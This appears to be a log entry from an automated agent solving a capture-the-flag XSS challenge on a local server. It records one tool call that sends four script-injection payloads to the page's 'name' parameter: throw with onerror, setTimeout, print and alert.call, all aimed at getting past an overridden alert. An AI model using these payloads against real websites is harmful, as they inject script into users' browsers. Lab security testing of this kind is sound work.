# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 onerror/throw、setTimeout、print、call 四种触发方式绕过 alert 覆写","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":4,"query":{"name":"{{params(p)}}"},"regexp-match":"solution-text|Fail|Congrat|flag|instead of","url":"http://127.0.0.1:32848/page","variables":{"p":["\u003cscript\u003eonerror=alert;throw 'XSS'\u003c/script\u003e","\u003cscript\u003esetTimeout(\"alert('XSS')\")\u003c/script\u003e","\u003cscript\u003eprint('XSS')\u003c/script\u003e","\u003cscript\u003ealert.call(window,'XSS')\u003c/script\u003e"]}},"identifier":"xss_trigger_variants"}
```

